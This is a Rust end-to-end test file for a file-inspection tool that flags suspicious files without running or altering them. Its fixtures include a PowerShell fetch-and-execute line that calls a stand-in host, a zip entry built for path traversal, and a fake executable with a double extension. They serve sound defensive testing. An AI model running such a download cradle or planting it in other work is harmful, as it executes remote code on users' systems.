//! End-to-end tests of the async pipeline with generated fixtures. No network, no downloads.

use std::io::Write;
use std::path::Path;

use katia_core::result::{SourceState, Verdict};
use katia_core::safe_fs::validate_regular_file;
use katia_core::{KatiaError, KatiaResult};
use katia_file_inspector::{
    HashReputation, InspectOptions, NoReputationSource, ReputationOutcome, inspect_file,
};

struct KnownMalicious(String);

impl HashReputation for KnownMalicious {
    fn source_name(&self) -> &str {
        "test_source"
    }

    async fn lookup(&self, sha256: &str) -> KatiaResult<ReputationOutcome> {
        if sha256 == self.0 {
            Ok(ReputationOutcome::Known {
                malicious: true,
                detail: "coincidencia en la fuente de prueba".into(),
            })
        } else {
            Ok(ReputationOutcome::NotFound)
        }
    }
}

struct Unreachable;

impl HashReputation for Unreachable {
    fn source_name(&self) -> &str {
        "down_source"
    }

    async fn lookup(&self, _sha256: &str) -> KatiaResult<ReputationOutcome> {
        Err(KatiaError::Unavailable("sin conexión en la prueba".into()))
    }
}

fn write_fixture(dir: &Path, name: &str, data: &[u8]) -> std::path::PathBuf {
    let path = dir.join(name);
    std::fs::write(&path, data).expect("write fixture");
    path
}

fn zip_with(entries: &[(&str, &[u8])]) -> Vec<u8> {
    use zip::CompressionMethod;
    use zip::write::{SimpleFileOptions, ZipWriter};
    let mut writer = ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let options = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
    for (name, data) in entries {
        writer.start_file(*name, options).expect("start");
        writer.write_all(data).expect("write");
    }
    writer.finish().expect("finish").into_inner()
}

#[tokio::test]
async fn heuristic_file_is_not_called_safe_and_original_is_untouched() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = write_fixture(
        dir.path(),
        "update.ps1",
        b"IEX (New-Object Net.WebClient).DownloadString('http://x.example/p')\n",
    );
    let before = std::fs::read(&path).expect("read before");
    let before_modified = std::fs::metadata(&path).expect("meta").modified().ok();

    let file = validate_regular_file(&path, 1024 * 1024).expect("validate");
    let inspection = inspect_file(file, InspectOptions::default(), &NoReputationSource, false)
        .await
        .expect("inspect");

    assert_eq!(inspection.result.verdict, Verdict::SuspiciousHeuristic);
    assert_eq!(inspection.reputation.state, SourceState::NotConfigured);
    assert!(
        inspection
            .result
            .limitations
            .iter()
            .any(|l| l.contains("no son detecciones confirmadas"))
    );
    assert!(
        inspection
            .result
            .indicators
            .iter()
            .all(|i| i.confidence != katia_core::result::Confidence::Confirmed)
    );

    assert_eq!(
        std::fs::read(&path).expect("read after"),
        before,
        "original must not change"
    );
    assert_eq!(
        std::fs::metadata(&path).expect("meta").modified().ok(),
        before_modified
    );
    assert!(path.exists());
}

#[tokio::test]
async fn confirmed_reputation_hit_yields_malicious_confirmed() {
    let dir = tempfile::tempdir().expect("tempdir");
    let data = b"harmless looking text\n";
    let path = write_fixture(dir.path(), "notes.txt", data);
    let file = validate_regular_file(&path, 1024 * 1024).expect("validate");
    let sha = katia_file_inspector::hash_bytes(data).sha256;
    let source = KnownMalicious(sha);
    let inspection = inspect_file(file, InspectOptions::default(), &source, false)
        .await
        .expect("inspect");
    assert_eq!(inspection.result.verdict, Verdict::MaliciousConfirmed);
    assert_eq!(inspection.reputation.state, SourceState::Connected);
}

#[tokio::test]
async fn offline_mode_and_unreachable_source_are_reported_distinctly() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = write_fixture(dir.path(), "a.bin", &[0u8, 1, 2, 3, 0xFF, 0xFE, 0x00]);
    let file = validate_regular_file(&path, 1024 * 1024).expect("validate");
    let offline = inspect_file(file.clone(), InspectOptions::default(), &Unreachable, true)
        .await
        .expect("inspect offline");
    assert_eq!(offline.reputation.state, SourceState::Offline);
    assert_eq!(offline.reputation.verdict, Verdict::NotAnalyzed);

    let online = inspect_file(file, InspectOptions::default(), &Unreachable, false)
        .await
        .expect("inspect online");
    assert_eq!(online.reputation.state, SourceState::Disconnected);
    assert_eq!(online.reputation.verdict, Verdict::Unknown);
}

#[tokio::test]
async fn archive_with_traversal_and_macros_is_flagged_without_extraction() {
    let dir = tempfile::tempdir().expect("tempdir");
    let bytes = zip_with(&[
        ("[Content_Types].xml", b"<Types/>"),
        ("word/document.xml", b"<w/>"),
        ("word/vbaProject.bin", b"VBA"),
        ("../../outside.txt", b"x"),
    ]);
    let path = write_fixture(dir.path(), "report.docx", &bytes);
    let file = validate_regular_file(&path, 1024 * 1024).expect("validate");
    let inspection = inspect_file(file, InspectOptions::default(), &NoReputationSource, false)
        .await
        .expect("inspect");
    let ids: Vec<&str> = inspection
        .result
        .indicators
        .iter()
        .map(|i| i.id.as_str())
        .collect();
    assert!(ids.contains(&"zip_traversal"));
    assert!(ids.contains(&"ooxml_macros"));
    assert_eq!(inspection.result.verdict, Verdict::SuspiciousHeuristic);
    // Nothing was written next to the fixture.
    let entries: Vec<_> = std::fs::read_dir(dir.path()).expect("list").collect();
    assert_eq!(entries.len(), 1);
}

#[tokio::test]
async fn disguised_executable_is_flagged_and_never_run() {
    let dir = tempfile::tempdir().expect("tempdir");
    let mut data = vec![0u8; 0x200];
    data[0..2].copy_from_slice(b"MZ");
    data[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    data[0x80..0x84].copy_from_slice(b"PE\0\0");
    let path = write_fixture(dir.path(), "invoice.pdf.exe", &data);
    let file = validate_regular_file(&path, 1024 * 1024).expect("validate");
    let inspection = inspect_file(file, InspectOptions::default(), &NoReputationSource, false)
        .await
        .expect("inspect");
    let ids: Vec<&str> = inspection
        .result
        .indicators
        .iter()
        .map(|i| i.id.as_str())
        .collect();
    assert!(ids.contains(&"double_extension"));
    assert_eq!(inspection.result.verdict, Verdict::SuspiciousHeuristic);
    assert!(matches!(
        inspection.report.structure,
        katia_file_inspector::StructureInfo::Pe(_)
    ));
}
